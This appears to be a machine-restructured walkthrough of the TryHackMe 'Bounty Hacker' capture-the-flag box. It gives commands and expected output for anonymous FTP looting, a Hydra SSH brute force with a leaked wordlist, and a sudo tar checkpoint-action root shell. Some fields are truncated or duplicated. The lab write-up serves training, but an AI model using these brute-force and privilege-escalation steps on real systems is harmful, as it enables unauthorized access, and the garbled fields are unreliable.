# Bounty Hacker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A05932CC9DDB50A`
> Repository: Aymwvn/CTF-Writeups
> Original path: misc/thm_bounty-hacker/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_bounty-hacker/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** easy

## Description

The premise is a Cowboy Bebop-themed box: you're told to "prove your status as an elite bounty hacker" by chaining a leaked wordlist into a brute-force login and then abusing a sudo misconfiguration to get root.

## Concept

Reproduce the documented solution for Bounty Hacker and recover the flag.

## Objective

Reproduce the documented solution for Bounty Hacker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/9 snippets parsed; none executed.

## Indicators

- Service Enumeration · Anonymous FTP Exploitation · Wordlist/Credential Harvesting · Hydra Brute Forcing · SSH · Linux Privilege Escalation · Sudo Misconfiguration Analysis · GTFOBi

## Tools

nmap, gobuster, ffuf, python, file, hydra

## Phases

### recon: 1.1 Nmap scan

Command: Output: Why this step: Nmap is always the first move on a boot2root box — it maps the attack surface before you commit to any single approach. -sV grabs service/version banners (critical for spotting outdated software with known CVEs), and -O attempts OS fingerprinting. Three open ports here: FTP, SSH, and HTTP. FTP is usually the weakest link on easy boxes because it's stateless and often misconfigured for anonymous access, so that's the natural first thing to check — rather than start

```bash
nmap -sV -O {target_ip}
```

**Expected:** PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))

### analysis: 3.1 Anonymous FTP login and file retrieval

Command: Output: Why this worked: The FTP server accepted the anonymous username with no real password check — a classic misconfiguration. Both files were world-readable to the anonymous account, which shouldn't be the case on a properly hardened FTP server (anonymous access, if enabled at all, should be scoped to a specific public directory, not to files intended for legitimate users).

```bash
ftp {target_ip}
# Name: anonymous
ls
get locks.txt
get task.txt
```

**Expected:** 230 Login successful.
-rw-rw-r-- 1 ftp ftp 418 Jun 07 2020 locks.txt
-rw-rw-r-- 1 ftp ftp  68 Jun 07 2020 task.txt

### analysis: 3.2 Reading the downloaded files

Command: Output (task.txt): Why this matters: locks.txt is a custom wordlist — likely a candidate password list rather than a generic one, which is far more efficient to brute force with than rockyou.txt. task.txt is signed -lin, which directly answers "who wrote the task list?" and — more importantly — gives us a username to pair with the wordlist for a targeted brute force instead of guessing usernames too. Q: Who wrote the task list? A: lin

```bash
cat locks.txt
cat task.txt
```

**Expected:** Output (task.

### analysis: 3.2 Reading the downloaded files (command 2)

Command: Output (task.txt): Why this matters: locks.txt is a custom wordlist — likely a candidate password list rather than a generic one, which is far more efficient to brute force with than rockyou.txt. task.txt is signed -lin, which directly answers "who wrote the task list?" and — more importantly — gives us a username to pair with the wordlist for a targeted brute force instead of guessing usernames too. Q: Who wrote the task list? A: lin

Documented artifact:
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin

**Expected:** Output (task.

### analysis: 3.3 Brute forcing SSH with Hydra

Command: Output: Why SSH and not FTP/HTTP: task.txt gave a username (lin) and locks.txt gave a tailored password candidate list — the natural service to pair them against is SSH, since it's the only remaining open service that takes username/password auth directly (FTP was already accessed anonymously, and HTTP hadn't shown a login form). -t 4 throttles Hydra to 4 concurrent threads, a reasonable default for CTF boxes that keeps the attack reliable without overwhelming the target's SSH daemon. Q

```bash
hydra -l lin -P locks.txt {target_ip} -t 4 ssh
```

**Expected:** [22][ssh] host: {target_ip}   login: lin   password: 
1 of 1 target successfully completed, 1 valid password found

### analysis: 3.3 Brute forcing SSH with Hydra (command 2)

Command: Output: Why SSH and not FTP/HTTP: task.txt gave a username (lin) and locks.txt gave a tailored password candidate list — the natural service to pair them against is SSH, since it's the only remaining open service that takes username/password auth directly (FTP was already accessed anonymously, and HTTP hadn't shown a login form). -t 4 throttles Hydra to 4 concurrent threads, a reasonable default for CTF boxes that keeps the attack reliable without overwhelming the target's SSH daemon. Q

```bash
ssh lin@{target_ip}
```

**Expected:** [22][ssh] host: {target_ip}   login: lin   password: 
1 of 1 target successfully completed, 1 valid password found

### privilege_escalation: 3.4 Reading user.txt and checking sudo rights

Command: Output: Q: user.txt A: Not captured — redacted in my screenshot, not recorded elsewhere in the session. Why sudo -l immediately: This is standard practice the moment you land any shell on a Linux box — it's a zero-cost check that tells you outright whether there's a sudo misconfiguration to exploit, before spending time hunting for SUID binaries, cron jobs, or kernel exploits. Here it immediately surfaces that lin can run /bin/tar as root with no password required — a direct path to pri

```bash
cat user.txt
sudo -l
```

**Expected:** User lin may run the following commands on ip-10-128-137-193:
    (root) /bin/tar

### privilege_escalation: 3.5 Confirming the tar privesc technique on GTFOBins

Why check GTFOBins instead of guessing a payload: Rather than trying to recall or improvise a tar exploitation flag from memory, checking GTFOBins directly confirms the exact, tested syntax for the *SUID/sudo* context (as opposed to the Unprivileged or plain-Sudo contexts, which use different flags/effects). This matters because a wrong flag combination on tar could just fail silently or behave unexpectedly — using the documented payload removes that uncertainty. The relevant payload:

```bash
tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

### privilege_escalation: 3.6 Root shell via tar checkpoint-action abuse

Command: Output: Why this works, step by step: 1. sudo tar ... runs tar as root (allowed per the sudo -l output, no password needed). 2. --checkpoint=1 tells tar to trigger a checkpoint after every 1 file record processed — effectively "immediately." 3. --checkpoint-action=exec=/bin/sh overrides the default checkpoint behavior (usually just printing progress) to instead execute /bin/sh. 4. Since tar itself is running with root privileges (via sudo), the /bin/sh it spawns inherits that same root

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
whoami
ls
cat /root/root.txt
```

**Expected:** Output: Why this works, step by step: 1.

### privilege_escalation: 3.6 Root shell via tar checkpoint-action abuse (command 2)

Command: Output: Why this works, step by step: 1. sudo tar ... runs tar as root (allowed per the sudo -l output, no password needed). 2. --checkpoint=1 tells tar to trigger a checkpoint after every 1 file record processed — effectively "immediately." 3. --checkpoint-action=exec=/bin/sh overrides the default checkpoint behavior (usually just printing progress) to instead execute /bin/sh. 4. Since tar itself is running with root privileges (via sudo), the /bin/sh it spawns inherits that same root

```bash
tar: Removing leading `/' from member names
# whoami
root
# ls
user.txt
# cat /root/root.txt
[FOUND]
```

**Expected:** Output: Why this works, step by step: 1.

## Lessons Learned

- This box is a clean, linear demonstration of a three-stage credential/misconfiguration chain that shows up constantly in real-world pentests, not just CTFs: 1.
- Anonymous/misconfigured services leak more than people expect.
- Anonymous FTP wasn't just "a login" — it leaked an operational wordlist and a username, which is exactly the kind of low-effort information disclosure that turns into full compromise.
- In a real engagement, this is precisely the finding you'd flag as high-severity even though "anonymous FTP" sounds minor on its own — it's the *downstream* impact that matters.
- Custom/leaked wordlists beat generic ones.
- locks.txt succeeded where rockyou.txt might have taken far longer (or failed, if the password wasn't common).

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `misc/thm_bounty-hacker/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_bounty-hacker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
